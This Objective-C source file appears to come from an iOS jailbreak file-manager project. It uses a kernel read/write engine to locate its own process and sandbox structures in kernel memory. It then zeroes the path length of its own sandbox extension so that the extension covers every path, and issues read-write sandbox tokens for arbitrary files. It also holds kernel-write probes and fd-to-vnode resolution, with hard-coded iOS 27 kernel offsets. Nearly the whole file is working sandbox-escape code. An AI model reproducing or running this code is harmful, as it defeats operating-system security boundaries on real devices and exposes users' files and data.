// SPDX-License-Identifier: GPL-3.0-only
//
//  FacetKRWFile.m
//  VFS/sandbox primitives on top of the Terminus KRW engine.
//
//  All kernel globals, KASLR, ANE carrier selection and MTE pointer handling
//  come from the vendored upstream Terminus runtime. This file only carries
//  the iOS 27 proc/fileglob/vnode/sandbox ABI field offsets used by Facet's
//  file layer and validates every chain with live kernel reads.
//

#import "FacetKRWFile.h"
#import "krw.h"
#import "krw_private.h"
#import "krw_api_internal.h"
#import "krw_internal.h"

#include <errno.h>
#include <dirent.h>
#include <fcntl.h>
#include <limits.h>
#include <mach/mach.h>
#include <mach/vm_map.h>
#include <mach/vm_region.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <time.h>
#include <unistd.h>
#import <dlfcn.h>
#import <objc/message.h>
#import <objc/runtime.h>

// Sandbox extension APIs used by the Terminus token path. These are the same
// private symbols Hotd0gShim.m uses for its external token flow.
extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

// iOS 27 kernel ABI field offsets. No device-specific kernel address is
// stored here: Terminus derives the runtime globals from the exact kernelcache
// and exposes the live PID-hash descriptor for process lookup.
static const uint32_t kProcRO = 0x18;
static const uint32_t kProcPID = 0x60;
static const uint32_t kProcPIDHashLink = 0xa0;
static const uint32_t kProcROTask = 0x8;
static const uint32_t kProcFdArray = 0xf8;
static const uint32_t kProcFdCwd = 0x118;
static const uint32_t kTaskThreads = 0x50;
static const uint32_t kThreadROOwner = 0x00;
static const uint32_t kThreadROProc = 0x18;
static const uint32_t kThreadROTask = 0x28;

// Sandbox extension set geometry (xnu 13432 / iOS 27).
static const uint32_t kUcredCrLabel = 0x78;
static const uint32_t kLabelSandbox = 0x10;
static const uint32_t kSandboxExtSet = 0x10;

// iOS 27.0.1 sandbox extension set (xnu 13432). Layout verified from the
// Terminus sandbox-token path used by FilzaJailed27:
//   sandbox + 0x10              extension set
//   set + 8 * 0..8              class buckets (djb2(class) % 9)
//   class node + 0x00 next, + 0x08 extension list
//   extension + 0x00 next, + 0x36 type, + 0x40 path pointer, + 0x48 path length
static const uint32_t kExtNext = 0x00;
static const uint32_t kExtType = 0x36;
static const uint32_t kExtPath = 0x40;
static const uint32_t kExtPathLength = 0x48;
static const uint32_t kClassNodeNext = 0x00;
static const uint32_t kClassNodeExtensions = 0x08;
// APFS vnode / fsnode geometry (iOS 17 through 27.2.1; 24A446 profile
// confirms v_data=0xe0, p_fd=0xd0, fd_ofiles=0x28, fd_cdir=0x48).
static const uint32_t kVnodeVData = 0xe0;
static const uint32_t kVnodeChildren = 0x30;
static const uint32_t kNamecacheNext = 0x10;
static const uint32_t kNamecacheVnode = 0x50;
static const uint32_t kFsnodeIno = 0x08;
static const uint32_t kFsnodeOwner = 0x80; // uid32, gid32
static const uint32_t kFsnodeMode = 0x88;  // mode16
static const unsigned kNamecacheMax = 512;
static const unsigned kSandboxClassBuckets = 9;
static const unsigned kSandboxSearchLimit = 4096;

// Terminus Duo pointer encoding. Classic 39-bit targets (including H17) are
// selected from the running kernel base rather than rejected by Duo-only
// heap range checks.
static const uint64_t kVAMask = 0x3ffffffffffULL;
static const uint64_t kVASign = 0x20000000000ULL;
static const uint64_t kTagMask = 0x0f00000000000000ULL;
static const uint64_t kClassicVAMask = 0x7fffffffffULL;
static const uint64_t kClassicVASign = 0x4000000000ULL;

static FacetKRWFileLogBlock gLogHandler;
static NSString *gLastError;
static BOOL gBulkOpen;
static BOOL gPrepared;
static BOOL gEscaped;
static uint64_t gOurProc;
static uint64_t gOurTask;

static void FacetLog(NSString *format, ...) __attribute__((format(NSString, 1, 2)));
// Every step is also appended to a durable on-disk log: when the kernel
// panics, the console stream loses its last lines but this file survives.
static int gDurableLogFD = -1;

FOUNDATION_EXPORT void FacetKRWFileSetDurableLog(const char *path) {
    if (gDurableLogFD >= 0) { close(gDurableLogFD); gDurableLogFD = -1; }
    if (!path) return;
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    gDurableLogFD = fd;
}

static void FacetLog(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *message = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (gDurableLogFD >= 0) {
        NSData *line = [[message stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
        if (line) {
            write(gDurableLogFD, line.bytes, line.length);
            fsync(gDurableLogFD);
        }
    }
    if (gLogHandler) gLogHandler(message);
    NSLog(@"[FacetKRWFile] %@", message);
}

static void FacetSetError(NSString *format, ...) __attribute__((format(NSString, 1, 2)));
static void FacetSetError(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    gLastError = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (gLogHandler) gLogHandler([@"error: " stringByAppendingString:gLastError]);
    NSLog(@"[FacetKRWFile] error: %@", gLastError);
}

static BOOL FacetUsesClassicVA(void) {
    static int classic = -1;
    if (classic < 0) {
        uint64_t base = krw_info().kernelBase;
        classic = base &&
            (base & 0xffffff0000000000ULL) == 0xffffff0000000000ULL;
    }
    return classic == 1;
}

static uint64_t FacetVAMask(void) {
    return FacetUsesClassicVA() ? kClassicVAMask : kVAMask;
}

static uint64_t FacetVASign(void) {
    return FacetUsesClassicVA() ? kClassicVASign : kVASign;
}

static uint64_t FacetCanonicalize(uint64_t value) {
    uint64_t mask = FacetVAMask();
    uint64_t sign = FacetVASign();
    value &= mask;
    if (value & sign) value |= ~mask;
    return value;
}

static BOOL FacetIsKernelPointer(uint64_t value) {
    if (!value) return NO;
    uint64_t canonical = FacetCanonicalize(value);
    if (FacetUsesClassicVA()) {
        return (canonical & 0xffff000000000000ULL) == 0xffff000000000000ULL &&
            (canonical & kClassicVASign) != 0;
    }
    uint64_t normalized = canonical | kTagMask;
    return (normalized & 0xffff800000000000ULL) == 0xffff800000000000ULL &&
        (canonical & kVASign) != 0;
}

// Heap objects (task, proc, vm_map, ucred, label, sandbox) live in the kernel
// zone map. Requiring this range prevents a bogus pointer field from turning
// into a read of the kernel text/SPTM physical aperture.
static BOOL FacetIsHeapPointer(uint64_t value) {
    if (!FacetIsKernelPointer(value)) return NO;
    uint64_t canonical = FacetCanonicalize(value);
    if (FacetUsesClassicVA()) {
        // Match Terminus's live socket-carrier pointer range for 39-bit
        // kernels. The old c0..f0 window rejected valid A18 (iPhone17,1) zone
        // pointers (for example fileproc) as "no live fileproc".
        // The proc/fd/vnode/sandbox chain checks below remain authoritative.
        uint64_t top = canonical >> 32;
        return top >= 0xffffff80ULL && top <= 0xfffffffeULL;
    }
    uint64_t normalized = canonical | kTagMask;
    return normalized >= 0xfffffe1000000000ULL &&
        normalized < 0xfffffe4000000000ULL;
}

// Hardware MTE (FEAT_MTE) tells us whether the kalloc type tag in bits 56-59
// is a *real* memory tag the CPU validates on access. On HW-MTE parts (A19 Pro
// and up) the tag must be preserved — stripping it before a tagged access can
// raise a tag-check fault / panic. On parts WITHOUT hardware MTE (A16 and
// earlier) the same high nibble is only a software allocator tag; the CPU does
// not validate it, but a tagged virtual address like 0xfaff... fails the
// kernel's access_ok() when the socket carrier hands it to copyin/copyout as a
// user-buffer address, yielding EFAULT. So on non-MTE parts we must normalize
// (strip) the tag down to a clean canonical kernel VA before accessing.
static BOOL FacetHasHardwareMTE(void) {
    static int mte = -1;
    if (mte < 0) {
        int value = 0;
        size_t size = sizeof(value);
        if (sysctlbyname("hw.optional.arm.FEAT_MTE", &value, &size, NULL, 0) == 0) {
            mte = value ? 1 : 0;
        } else {
            mte = 0;
        }
    }
    return mte == 1;
}

static uint64_t FacetPointerForAccess(uint64_t raw) {
    uint64_t canonical = FacetCanonicalize(raw);
    // On classic 39-bit kernels bits 59:56 are part of the canonical sign
    // extension (all 1s), NOT a kalloc tag. Clearing them with `& ~kTagMask`
    // below would turn 0xffffffe0… into 0xf0ffffe0…, a non-canonical address
    // the socket carrier's copy rejects with EFAULT. Return the clean
    // canonical address directly, matching Terminus's SocketPreflightPointer.
    if (FacetUsesClassicVA()) return canonical;
    // On 42-bit layouts the kalloc type tag in bits 59:56 is only meaningful on
    // hardware that actually validates it (FEAT_MTE); keep it there and strip
    // it otherwise so copyin's access_ok() check passes.
    uint64_t tag = FacetHasHardwareMTE() ? (raw & kTagMask) : 0;
    uint64_t simple = (canonical & ~kTagMask) | tag;
    if (FacetIsKernelPointer(simple)) return simple;

    // SPTM may store a pointer with an SMR-style transform instead of a plain
    // PAC-tagged pointer. This mirrors Terminus's RCDecodeSMRPointer.
    uint64_t mask = FacetVAMask();
    uint64_t sign = FacetVASign();
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return simple;
        value = (value & ~0x3fffULL & ~sign) | sign;
    } else {
        value &= ~0x1fULL;
    }
    uint64_t smrCanonical = FacetCanonicalize(value);
    uint64_t smr = (smrCanonical & ~kTagMask) | tag;
    return FacetIsKernelPointer(smr) ? smr : simple;
}

static BOOL FacetKRead(uint64_t address, void *buffer, size_t size) {
    int status = krw_kreadbuf(address, buffer, size);
    if (status != 0) {
        FacetSetError(@"kernel read 0x%llx size %zu failed (%d): %@",
                      (unsigned long long)address, size, status, krw_last_error());
        return NO;
    }
    return YES;
}

static BOOL FacetRead64Raw(uint64_t address, uint64_t *out) {
    uint64_t value = 0;
    if (!FacetKRead(address, &value, sizeof(value))) return NO;
    *out = value;
    return YES;
}

static BOOL FacetRead32(uint64_t address, uint32_t *out) {
    uint32_t value = 0;
    if (!FacetKRead(address, &value, sizeof(value))) return NO;
    *out = value;
    return YES;
}

static BOOL FacetReadPointer(uint64_t address, uint64_t *out) {
    uint64_t raw = 0;
    if (!FacetRead64Raw(address, &raw)) return NO;
    uint64_t pointer = FacetPointerForAccess(raw);
    if (!FacetIsHeapPointer(pointer)) {
        FacetSetError(@"pointer at 0x%llx is outside the kernel heap: raw=0x%llx",
                      (unsigned long long)address, (unsigned long long)raw);
        return NO;
    }
    *out = pointer;
    return YES;
}

static BOOL FacetUsesSocketCarrier(void) {
    return krw_uses_socket_carrier() ? YES : NO;
}

static BOOL FacetSocketArmHoldBegin(void) {
    return FacetUsesSocketCarrier() &&
        krw_socket_arm_hold_begin() == KRWStatusOK;
}

static void FacetSocketArmHoldEnd(BOOL held) {
    if (held) (void)krw_socket_arm_hold_end();
}

static int FacetKMax64(uint64_t address, uint64_t value) {
    // Socket targets have no ANE max carrier after ANE stops. The values used
    // by the file layer are complete qword replacements, so exact store is
    // equivalent there and includes its own readback.
    return FacetUsesSocketCarrier()
        ? krw_kwrite64_exact(address, value)
        : krw_kmax64(address, value);
}

static uint32_t FacetPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

static BOOL FacetFindSelfProc(void) {
    uint64_t descriptorAddr = 0;
    if (krw_pid_hash_descriptor(&descriptorAddr) != KRWStatusOK || !descriptorAddr) {
        FacetSetError(@"Terminus PID-hash descriptor unavailable: %@",
                      krw_last_error());
        return NO;
    }
    // krw_pid_hash_descriptor returns the slid *address* of the packed
    // descriptor, not its value — Terminus's socket carrier reads the word at
    // this address before decoding it (see krw_socket.m). Dereference it here
    // too; treating the address itself as the descriptor yields a bogus shift
    // (e.g. 0xfffffe00…>>48 & 0xff), which is what broke self-proc discovery.
    uint64_t descriptor = 0;
    if (!FacetRead64Raw(descriptorAddr, &descriptor)) return NO;
    // The kernel packs the bucket-mask shift into bits 55:48 (8 bits); the
    // table pointer lives in the low virtual-address bits with its MTE tag.
    unsigned shift = (unsigned)((descriptor >> 48) & 0xff);
    if (shift < 32 || shift > 63) {
        FacetSetError(@"Terminus PID-hash descriptor has an invalid shift (%u)",
                      shift);
        return NO;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        FacetSetError(@"Terminus PID-hash descriptor has an invalid mask (shift=%u)",
                      shift);
        return NO;
    }
    uint64_t table = FacetPointerForAccess(descriptor);
    if (!FacetIsHeapPointer(table)) {
        FacetSetError(@"PID-hash table 0x%llx is outside the kernel heap",
                      (unsigned long long)table);
        return NO;
    }
    uint32_t selfPID = (uint32_t)getpid();
    uint64_t index = FacetPIDHash(selfPID) & (uint32_t)mask;
    uint64_t rawLink = 0;
    if (!FacetRead64Raw(table + index * sizeof(uint64_t), &rawLink)) return NO;
    for (unsigned chain = 0; chain < 24 && rawLink; chain++) {
        uint64_t link = FacetPointerForAccess(rawLink);
        if (!FacetIsHeapPointer(link) || link < kProcPIDHashLink) break;
        uint64_t proc = link - kProcPIDHashLink;
        uint32_t pid = 0;
        if (!FacetRead32(proc + kProcPID, &pid)) return NO;
        if (pid == selfPID) {
            uint64_t procRO = 0, task = 0;
            if (!FacetReadPointer(proc + kProcRO, &procRO) ||
                !FacetReadPointer(procRO + kProcROTask, &task) ||
                !FacetIsHeapPointer(task)) {
                FacetSetError(@"live proc_ro/task relationship did not resolve for proc 0x%llx",
                              (unsigned long long)proc);
                return NO;
            }
            gOurProc = proc;
            gOurTask = task;
            FacetLog(@"PID-hash proc=0x%llx proc_ro=0x%llx task=0x%llx pid=%u",
                     (unsigned long long)proc, (unsigned long long)procRO,
                     (unsigned long long)task, selfPID);
            return YES;
        }
        if (!FacetRead64Raw(link, &rawLink)) return NO;
    }
    FacetSetError(@"PID %u not found in Terminus PID-hash table", selfPID);
    return NO;
}

static void FacetValidateTaskChain(void) {
    uint64_t firstThread = 0;
    if (!FacetReadPointer(gOurTask + kTaskThreads, &firstThread)) {
        FacetLog(@"task validation: first thread unavailable");
        return;
    }
    for (uint32_t troOffset = 0x408; troOffset <= 0x428; troOffset += 8) {
        uint64_t tro = 0, owner = 0, troTask = 0, troProc = 0;
        if (!FacetReadPointer(firstThread + troOffset, &tro)) continue;
        if (!FacetReadPointer(tro + kThreadROOwner, &owner) ||
            owner != firstThread) continue;
        if (!FacetReadPointer(tro + kThreadROTask, &troTask) ||
            troTask != gOurTask) continue;
        if (!FacetReadPointer(tro + kThreadROProc, &troProc) ||
            troProc != gOurProc) continue;
        FacetLog(@"task validation: task=0x%llx thread=0x%llx tro=0x%llx t_tro=0x%x owner/task/proc match",
                 (unsigned long long)gOurTask,
                 (unsigned long long)firstThread,
                 (unsigned long long)tro, troOffset);
        return;
    }
    FacetLog(@"task validation: no matching thread_ro for task=0x%llx thread=0x%llx proc=0x%llx",
             (unsigned long long)gOurTask,
             (unsigned long long)firstThread,
             (unsigned long long)gOurProc);
}

// Decode a kernel data pointer carrying a PAC signature/MTE tag. This mirrors
// Terminus's pointer handling: the tag bits must be preserved for the kernel
// copy the read crosses.
static uint64_t FacetSandboxDecodePointer(uint64_t raw) {
    if (!raw) return 0;
    uint64_t decoded = FacetPointerForAccess(raw);
    if (FacetIsKernelPointer(decoded)) return decoded;
    if (FacetUsesClassicVA()) {
        uint64_t forced = FacetCanonicalize(raw | 0xffffff8000000000ULL);
        return FacetIsKernelPointer(forced) ? forced : 0;
    }
    uint64_t forced = raw | 0xf0ff800000000000ULL;
    if (FacetIsKernelPointer(forced)) return forced;
    return 0;
}

static BOOL FacetSandboxReadPointer(uint64_t address, uint64_t *out) {
    uint64_t raw = 0;
    if (!FacetRead64Raw(address, &raw)) return NO;
    uint64_t pointer = FacetSandboxDecodePointer(raw);
    if (!pointer) return NO;
    *out = pointer;
    return YES;
}

static BOOL FacetSandboxReadPath(uint64_t extension, const char *wantedPath,
                                 size_t wantedLength) {
    uint8_t type = 0xff;
    uint64_t pathRaw = 0, length = 0;
    if (!FacetRead64Raw(extension + kExtPath, &pathRaw) ||
        !FacetRead64Raw(extension + kExtPathLength, &length)) {
        return NO;
    }
    if (wantedLength >= PATH_MAX || length != wantedLength) return NO;
    if (!FacetKRead(extension + kExtType, &type, sizeof(type))) return NO;
    if (type != 0) return NO; // only file extensions (not directories)
    uint64_t path = FacetSandboxDecodePointer(pathRaw);
    if (!path) return NO;
    char stored[PATH_MAX] = {0};
    if (!FacetKRead(path, stored, wantedLength)) return NO;
    return memcmp(stored, wantedPath, wantedLength) == 0;
}

// Terminus's public buffer writer performs the carrier-specific exact
// sequence, readback and rollback internally. A zero store is simply an
// eight-byte buffer write.
static int FacetKZero64(uint64_t address) {
    uint64_t zero = 0;
    return krw_kwritebuf(address, &zero, sizeof(zero));
}

// Find the consumed extension for our own container inside the process's
// sandbox extension set. Returns the extension object and the proc_ro offset
// that produced the ucred chain.
static BOOL FacetFindOwnSandboxExtension(const char *ownPath,
                                         uint64_t *extensionOut,
                                         uint32_t *ucredOffsetOut) {
    uint64_t procRO = 0;
    if (!FacetReadPointer(gOurProc + kProcRO, &procRO)) return NO;

    // The Terminus table records p_ucred at +0x30 for 24A446. The remaining
    // candidates are fallbacks for nearby builds and are only treated as a
    // ucred when the full label -> sandbox -> extension-set chain validates.
    static const uint32_t kCredOffsets[] = {
        0x30, 0x28, 0x20, 0x18, 0x10, 0x38, 0x40
    };
    const size_t wanted = strlen(ownPath);

    for (unsigned i = 0; i < sizeof(kCredOffsets) / sizeof(*kCredOffsets); i++) {
        uint32_t off = kCredOffsets[i];
        uint64_t raws[5] = {0, 0, 0, 0, 0};
        if (!FacetRead64Raw(procRO + off, &raws[0])) continue;
        uint64_t ucred = FacetSandboxDecodePointer(raws[0]);
        if (!ucred || !FacetIsKernelPointer(ucred)) continue;
        if (!FacetRead64Raw(ucred + kUcredCrLabel, &raws[1])) continue;
        uint64_t label = FacetSandboxDecodePointer(raws[1]);
        if (!label) continue;
        if (!FacetRead64Raw(label + kLabelSandbox, &raws[2])) continue;
        uint64_t sandbox = FacetSandboxDecodePointer(raws[2]);
        if (!sandbox) continue;
        if (!FacetRead64Raw(sandbox + kSandboxExtSet, &raws[3])) continue;
        uint64_t set = FacetSandboxDecodePointer(raws[3]);
        if (!set) continue;

        for (unsigned bucket = 0; bucket < kSandboxClassBuckets; bucket++) {
            uint64_t node = 0;
            if (!FacetSandboxReadPointer(set + bucket * 8, &node)) continue;
            for (unsigned n = 0; node && n < kSandboxSearchLimit; n++) {
                uint64_t extension = 0;
                if (FacetSandboxReadPointer(node + kClassNodeExtensions,
                                            &extension)) {
                    for (unsigned e = 0; extension && e < kSandboxSearchLimit; e++) {
                        if (FacetSandboxReadPath(extension, ownPath, wanted)) {
                                                    *extensionOut = extension;
                            if (ucredOffsetOut) *ucredOffsetOut = off;
                            FacetLog(@"sandbox own extension 0x%llx bucket=%u ucred=0x%llx proc_ro+0x%x",
                                     (unsigned long long)extension, bucket,
                                     (unsigned long long)ucred, off);
                            return YES;
                        }
                        uint64_t next = 0;
                        if (!FacetSandboxReadPointer(extension + kExtNext, &next)) break;
                        extension = next;
                    }
                }
                uint64_t nextNode = 0;
                if (!FacetSandboxReadPointer(node + kClassNodeNext, &nextNode)) break;
                node = nextNode;
            }
        }
    }
    return NO;
}

FOUNDATION_EXPORT NSDictionary<NSString *, NSString *> *
FacetKRWIssueSandboxTokens(NSArray<NSString *> *paths,
                           NSString * _Nullable * _Nullable failure) {
    @autoreleasepool {
        NSMutableDictionary<NSString *, NSString *> *tokens =
            [NSMutableDictionary dictionary];
        int64_t ownHandle = -1;
        NSString *error = nil;

        @try {
            if (paths.count == 0) {
                error = @"no sandbox paths requested";
                if (failure) *failure = error;
                return nil;
            }
            if (FacetKRWFilePrepare() != 0) {
                error = FacetKRWFileLastError();
                if (failure) *failure = error;
                return nil;
            }

            // An ordinary extension for a directory this process already owns.
            NSString *temporary = [NSTemporaryDirectory()
                stringByStandardizingPath];
            char resolved[PATH_MAX] = {0};
            const char *temporaryPath = temporary.fileSystemRepresentation;
            if (!realpath(temporaryPath, resolved)) {
                error = [NSString stringWithFormat:
                    @"realpath(%@) failed: %s", temporary, strerror(errno)];
                if (failure) *failure = error;
                return nil;
            }
            size_t ownLength = strlen(resolved);
            while (ownLength > 1 && resolved[ownLength - 1] == '/') {
                resolved[--ownLength] = 0;
            }
            char *ownToken = sandbox_extension_issue_file(
                "com.apple.app-sandbox.read-write", resolved, 0);
            if (!ownToken) {
                error = [NSString stringWithFormat:
                    @"sandbox_extension_issue_file(%s) failed: %s",
                    resolved, strerror(errno)];
                if (failure) *failure = error;
                return nil;
            }
            ownHandle = sandbox_extension_consume(ownToken);
            free(ownToken);
            if (ownHandle < 0) {
                error = [NSString stringWithFormat:
                    @"sandbox_extension_consume failed: %s", strerror(errno)];
                if (failure) *failure = error;
                return nil;
            }

            FacetLog(@"locating own extension for %s", resolved);
            uint64_t extension = 0;
            uint32_t ucredOffset = 0;
            if (!FacetFindOwnSandboxExtension(resolved, &extension,
                                              &ucredOffset)) {
                error = [NSString stringWithFormat:
                    @"own sandbox extension for %s not found in the extension set",
                    resolved];
                if (failure) *failure = error;
                return nil;
            }

            // Clearing the path length makes this extension a prefix of every
            // path. The carrier writes exactly these eight bytes and restores
            // the original word if readback fails.
            FacetLog(@"clearing own extension path length at 0x%llx",
                     (unsigned long long)(extension + kExtPathLength));
            int zeroStatus = FacetKZero64(extension + kExtPathLength);
            if (zeroStatus != KRWStatusOK) {
                error = [NSString stringWithFormat:
                    @"extension length clear failed: %@", krw_last_error()];
                if (failure) *failure = error;
                return nil;
            }
            FacetLog(@"reading back cleared extension path length");
            uint64_t lengthAfter = ~0ULL;
            if (!FacetRead64Raw(extension + kExtPathLength, &lengthAfter) ||
                lengthAfter != 0) {
                error = [NSString stringWithFormat:
                    @"extension length readback 0x%llx", (unsigned long long)lengthAfter];
                if (failure) *failure = error;
                return nil;
            }

            for (NSString *path in paths) {
                const char *filePath = path.fileSystemRepresentation;
                if (!filePath || filePath[0] != '/') continue;
                errno = 0;
                char *issued = sandbox_extension_issue_file(
                    "com.apple.app-sandbox.read-write", filePath, 0);
                if (!issued) {
                    FacetLog(@"token for %@ refused (errno %d: %s)", path,
                             errno, strerror(errno));
                    if (!error) {
                        error = [NSString stringWithFormat:
                            @"token for %@ refused: %s", path, strerror(errno)];
                    }
                    continue;
                }
                tokens[path] = [NSString stringWithUTF8String:issued];
                free(issued);
                FacetLog(@"sandbox token issued for %@", path);
            }

            if (tokens.count == 0) {
                if (!error) error = @"no sandbox tokens were issued";
                if (failure) *failure = error;
                return nil;
            }
            if (failure) *failure = error;
            gEscaped = YES;
            gLastError = @"";
            FacetLog(@"issued %lu sandbox token(s) using proc_ro+0x%x",
                     (unsigned long)tokens.count, ucredOffset);
            return tokens;
        } @finally {
            if (ownHandle >= 0) {
                int released = sandbox_extension_release(ownHandle);
                FacetLog(@"own sandbox extension released=%d", released == 0);
            }
        }
    }
}

// Real reversible read/write/restore proof in Terminus's runtime scratch.
// The carrier-specific exact/readback/rollback logic stays inside Terminus.
FOUNDATION_EXPORT int FacetKRWRunProbe(void) {
    @autoreleasepool {
        if (!krw_is_ready()) {
            FacetSetError(@"Terminus KRW is not initialized");
            return -1;
        }
        NSRecursiveLock *lock = KRWAPILock();
        [lock lock];
        @try {
            KRWContext *context = KRWAPIContext();
            uint64_t scratch = context ? context.reversibleScratchBase : 0;
            if (!scratch) {
                FacetSetError(@"Terminus reversible scratch is unavailable");
                return -2;
            }
            uint64_t original = 0, pattern = 0, readback = 0, restored = 0;
            if (krw_kreadbuf(scratch, &original, sizeof(original)) != KRWStatusOK) {
                FacetSetError(@"probe scratch read failed: %@", krw_last_error());
                return -3;
            }
            pattern = original ^ 0x5a5a5a5a5a5a5a5aULL;
            if (pattern == original) pattern = ~original;
            if (krw_kwritebuf(scratch, &pattern, sizeof(pattern)) != KRWStatusOK) {
                FacetSetError(@"probe scratch write failed: %@", krw_last_error());
                (void)krw_kwritebuf(scratch, &original, sizeof(original));
                return -4;
            }
            if (krw_kreadbuf(scratch, &readback, sizeof(readback)) != KRWStatusOK ||
                readback != pattern) {
                FacetSetError(@"probe scratch readback 0x%llx expected 0x%llx",
                              (unsigned long long)readback,
                              (unsigned long long)pattern);
                (void)krw_kwritebuf(scratch, &original, sizeof(original));
                return -5;
            }
            if (krw_kwritebuf(scratch, &original, sizeof(original)) != KRWStatusOK) {
                FacetSetError(@"probe scratch restore failed: %@", krw_last_error());
                return -6;
            }
            if (krw_kreadbuf(scratch, &restored, sizeof(restored)) != KRWStatusOK ||
                restored != original) {
                FacetSetError(@"probe scratch restore readback 0x%llx expected 0x%llx",
                              (unsigned long long)restored,
                              (unsigned long long)original);
                return -7;
            }
            gLastError = @"";
            FacetLog(@"Terminus reversible probe PASS scratch=0x%llx original=0x%llx",
                     (unsigned long long)scratch,
                     (unsigned long long)original);
            return KRWStatusOK;
        } @finally {
            [lock unlock];
        }
    }
}

FOUNDATION_EXPORT void FacetKRWFileSetLogHandler(FacetKRWFileLogBlock handler) {
    gLogHandler = [handler copy];
}

static BOOL FacetResolveFileglob(int fd, uint64_t *fileglobOut, uint64_t *headerOut);
static BOOL FacetResolveVnode(uint64_t fileglob, uint64_t *vnodeOut);
static BOOL FacetResolveMount(uint64_t vnode, uint64_t *mountOut, uint32_t *flagOffsetOut);
static BOOL FacetValidateFileLayout(void);

FOUNDATION_EXPORT int FacetKRWFilePrepare(void) {
    @autoreleasepool {
        if (gPrepared) return 0;
        if (!krw_is_ready()) {
            FacetSetError(@"Terminus KRW is not initialized");
            return -1;
        }
        if (!gBulkOpen && !FacetUsesSocketCarrier()) {
            int status = krw_kread_bulk_session_begin();
            if (status == KRWStatusOK) {
                gBulkOpen = YES;
            } else {
                FacetSetError(@"bulk-read session begin failed (%d): %@",
                              status, krw_last_error());
                return -3;
            }
        }
        BOOL socketHold = FacetSocketArmHoldBegin();
        if (!FacetFindSelfProc()) {
            // FacetFindSelfProc already set the specific failure (PID-hash
            // descriptor, chain walk, or proc_ro/task resolution). Do not
            // overwrite it with a generic message — the real cause is what we
            // need to diagnose a per-device proc-discovery failure.
            if (gLastError.length == 0) {
                FacetSetError(@"self proc/task discovery failed");
            }
            FacetSocketArmHoldEnd(socketHold);
            FacetKRWFileEnd();
            return -4;
        }
        if (!FacetIsHeapPointer(gOurTask)) {
            FacetSetError(@"resolved task 0x%llx is outside the kernel heap",
                          (unsigned long long)gOurTask);
            FacetSocketArmHoldEnd(socketHold);
            FacetKRWFileEnd();
            return -4;
        }
        FacetValidateTaskChain();
        if (!FacetValidateFileLayout()) {
            FacetSocketArmHoldEnd(socketHold);
            FacetKRWFileEnd();
            return -5;
        }
        FacetSocketArmHoldEnd(socketHold);
        gPrepared = YES;
        FacetLog(@"prepared pid=%d proc=0x%llx task=0x%llx carrier=%@",
                 getpid(), (unsigned long long)gOurProc,
                 (unsigned long long)gOurTask,
                 FacetUsesSocketCarrier() ? @"socket" : @"ane");
        return 0;
    }
}

// Resolve fd -> fileproc -> fileglob for this process (iOS 27 layout,
// cross-checked against fcntl in the 24A446 kernel: proc+0xf8 is the
// PAC-signed fd array, fileproc+0x10 the PAC-signed fileglob, fg_flag and
// fg_type live at +0x10/+0x14, fg_data at +0x38).
// The read carrier dereferences the qword 0x28 past every address it reads,
// i.e. array[fd+5], so fd..fd+5 must all be open.
static BOOL FacetResolveFileglob(int fd, uint64_t *fileglobOut, uint64_t *headerOut) {
    uint64_t raw = 0, array = 0, fileproc = 0, fileglob = 0, header = 0;
    FacetLog(@"fg: reading fd array pointer (proc+0xf8)");
    if (!FacetRead64Raw(gOurProc + kProcFdArray, &raw) ||
        !FacetIsHeapPointer(array = FacetPointerForAccess(raw))) {
        FacetSetError(@"proc+0xf8 is not a heap pointer (0x%llx)", (unsigned long long)raw);
        return NO;
    }
    FacetLog(@"fg: fd array=0x%llx, reading slot %d", (unsigned long long)array, fd);
    uint64_t slotAddress = array + (uint64_t)fd * 8;
    uint64_t rawSlot = 0;
    if (!FacetRead64Raw(slotAddress, &rawSlot)) {
        FacetSetError(@"fd %d fileproc slot read failed at 0x%llx: %@",
                      fd, (unsigned long long)slotAddress, gLastError);
        return NO;
    }
    fileproc = FacetSandboxDecodePointer(rawSlot);
    if (!FacetIsHeapPointer(fileproc)) {
        FacetSetError(@"fd %d has no live fileproc (slot=0x%llx)", fd,
                      (unsigned long long)rawSlot);
        return NO;
    }
    FacetLog(@"fg: fileproc=0x%llx, reading fileglob", (unsigned long long)fileproc);
    if (!FacetRead64Raw(fileproc + 0x10, &raw) ||
        !FacetIsHeapPointer(fileglob = FacetPointerForAccess(raw))) {
        FacetSetError(@"fileproc 0x%llx has no fileglob", (unsigned long long)fileproc);
        return NO;
    }
    FacetLog(@"fg: fileglob=0x%llx, reading fg_flag/fg_type", (unsigned long long)fileglob);
    if (!FacetRead64Raw(fileglob + 0x10, &header) ||
        (uint32_t)(header >> 32) != 1 /* DTYPE_VNODE */) {
        FacetSetError(@"fileglob 0x%llx header 0x%llx is not a vnode",
                      (unsigned long long)fileglob, (unsigned long long)header);
        return NO;
    }
    FacetLog(@"fd %d: fileproc=0x%llx fileglob=0x%llx fg_flag=0x%x fg_type=%u",
             fd, (unsigned long long)fileproc, (unsigned long long)fileglob,
             (uint32_t)header, (uint32_t)(header >> 32));
    *fileglobOut = fileglob;
    *headerOut = header;
    return YES;
}

// System-volume (sealed, read-only) files: Filza's recipe for 24A446.
// v_writecount is vnode+0xb0 (vnode_rele_ext's panic argument) and v_mount is
// vnode+0xd8 (fstatfs); mnt_flag is located by its MNT_RDONLY|MNT_ROOTFS bits.
static const uint32_t kVnodeVWritecount = 0xb0;
static const uint32_t kVnodeVMount = 0xd8;
static const uint32_t kFileglobFgData = 0x38;
static BOOL FacetResolveVnode(uint64_t fileglob, uint64_t *vnodeOut);

